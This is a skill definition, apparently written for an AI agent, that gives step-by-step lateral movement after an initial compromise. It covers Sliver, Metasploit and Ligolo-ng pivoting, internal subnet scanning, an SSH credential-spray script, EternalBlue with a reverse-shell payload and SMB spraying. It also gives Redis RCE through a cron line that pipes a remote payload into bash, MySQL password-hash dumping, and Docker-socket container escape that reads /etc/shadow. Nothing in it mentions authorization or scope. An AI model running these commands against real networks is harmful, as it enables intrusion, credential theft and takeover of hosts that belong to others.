---
name: lateral-move
description: "Invoke this skill after gaining initial access to pivot to internal network hosts. Uses Sliver SOCKS5 tunnel or Ligolo-ng for transparent pivoting. Covers: internal subnet scan, credential spray, SMB/SSH lateral, container escape."
---

# lateral-move: network pivoting and lateral movement

## Prerequisites

- Active Sliver or Meterpreter session on compromised host
- Internal network discovered in post-exploit phase

## Method 1 — Sliver SOCKS5 tunnel (recommended)

```bash
# Step 1: Start SOCKS5 proxy on Sliver session
echo "use SESSION_ID
socks5 start --host 127.0.0.1 --port 1080
exit" | sliver-client --config /sliver-data/operator.cfg

# Step 2: Confirm proxy is running
ss -tlnp | grep 1080

# Step 3: Configure proxychains
cat > /tmp/proxychains.conf << 'EOF'
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
EOF

# Step 4: Scan internal subnet via tunnel
INTERNAL_SUBNET="10.0.0.0/24"  # from ifconfig on victim
proxychains -f /tmp/proxychains.conf nmap -sT -T2 --open \
  -p 22,80,443,445,3306,3389,5432,6379,8080,8443 \
  $INTERNAL_SUBNET -oG /workspace/lateral/internal-scan.txt 2>/dev/null

cat /workspace/lateral/internal-scan.txt | grep "open"
```

## Method 2 — MSF pivot

```bash
# Add pivot route via MSF session
msf-exec "use post/multi/manage/autoroute; set SESSION SESSION_ID; run"
msf-exec "route print"

# Port scan internal via MSF
msf-exec "use auxiliary/scanner/portscan/tcp; \
  set RHOSTS 10.0.0.0/24; set PORTS 22,80,445,3306; \
  set THREADS 10; run"
```

## Method 3 — Ligolo-ng (transparent proxy, faster)

```bash
# On artex (attacker):
./ligolo-proxy -selfcert -laddr 0.0.0.0:11601 &
# UI: start interface

# On victim (via shell):
./ligolo-agent -connect ARTEX_IP:11601 -ignore-cert

# In ligolo UI:
# session → start → add route 10.0.0.0/24 dev ligolo
# Now all traffic to 10.0.0.0/24 routes through victim

# Scan as if on internal network:
nmap -sV -T3 --open -p- 10.0.0.1 -oG /workspace/lateral/host.txt
```

## Lateral movement techniques

### SSH credential spray (from harvested creds)

```bash
INTERNAL_HOSTS=($(grep "open" /workspace/lateral/internal-scan.txt | awk '{print $1}'))
CREDS_FILE="/workspace/post/phase3-creds.txt"

# Extract username:password pairs
while IFS=: read user pass; do
  for host in "${INTERNAL_HOSTS[@]}"; do
    result=$(proxychains -f /tmp/proxychains.conf \
      sshpass -p "$pass" ssh -o ConnectTimeout=3 -o StrictHostKeyChecking=no \
      "$user@$host" "id; hostname" 2>/dev/null)
    if [[ -n "$result" ]]; then
      echo "[!!!] SSH SUCCESS: $user:$pass@$host"
      echo "$result"
    fi
  done
done < "$CREDS_FILE"
```

### SMB / Windows lateral (if Windows hosts found)

```bash
# Check for EternalBlue (MS17-010)
proxychains -f /tmp/proxychains.conf \
  nmap -p 445 --script smb-vuln-ms17-010 10.0.0.0/24 2>/dev/null | grep "VULNERABLE"

# If vulnerable:
msf-exec "use exploit/windows/smb/ms17_010_eternalblue; \
  set RHOSTS 10.0.0.1; set LHOST 0.0.0.0; set LPORT 4445; \
  set PAYLOAD windows/x64/meterpreter/reverse_tcp; run"

# NetExec (credential spray on SMB)
proxychains -f /tmp/proxychains.conf \
  netexec smb 10.0.0.0/24 -u USER -p PASSWORD --continue-on-success
```

### Redis (unauthenticated RCE — common in internal networks)

```bash
# Check for unauthenticated Redis
for host in $(grep "6379/open" /workspace/lateral/internal-scan.txt | awk '{print $1}'); do
  result=$(proxychains -f /tmp/proxychains.conf \
    redis-cli -h $host PING 2>/dev/null)
  if [[ "$result" == "PONG" ]]; then
    echo "[!!!] Unauthenticated Redis: $host"
    # RCE via cron:
    # proxychains redis-cli -h $host config set dir /var/spool/cron
    # proxychains redis-cli -h $host config set dbfilename root
    # proxychains redis-cli -h $host set x "\n* * * * * curl http://LHOST/s.elf|bash\n"
    # proxychains redis-cli -h $host save
  fi
done
```

### MySQL lateral (from harvested DB creds)

```bash
proxychains -f /tmp/proxychains.conf \
  mysql -h INTERNAL_MYSQL_HOST -u root -pROOT_PASS \
  -e "SHOW DATABASES; SELECT user,password FROM mysql.user;"
```

## Container escape (if inside Docker)

```bash
# Check if in container
cat /proc/1/cgroup | grep -i docker
ls /.dockerenv 2>/dev/null && echo "IN DOCKER"

# Check for privileged container
cat /proc/self/status | grep CapEff
# CapEff: 0000003fffffffff = ALL capabilities = privileged

# Escape via mounted docker socket
ls /var/run/docker.sock 2>/dev/null && echo "SOCKET EXPOSED"
docker -H unix:///var/run/docker.sock run -v /:/mnt --rm -it alpine \
  chroot /mnt sh -c "id; cat /etc/shadow | head -3"

# Escape via cgroup v1 (CVE-2022-0492)
# Escape via runc (CVE-2019-5736)
```

## Document pivot chain

```
Attack path documented:
[External] → [DMZ host A] → SOCKS5 tunnel → [Internal host B] → [Database C]
                             ↑ Sliver session
```

```bash
# Record complete lateral path
cat > /workspace/lateral/pivot-chain.txt << EOF
Pivot Chain — $(date)
====================
Entry: [initial_host] via [vuln_type]
Tunnel: Sliver SOCKS5 → localhost:1080
Internal hosts: $(cat /workspace/lateral/internal-scan.txt | grep "open" | wc -l) live
Compromised: [list]
Deepest access: [hostname / privilege level]
EOF
```
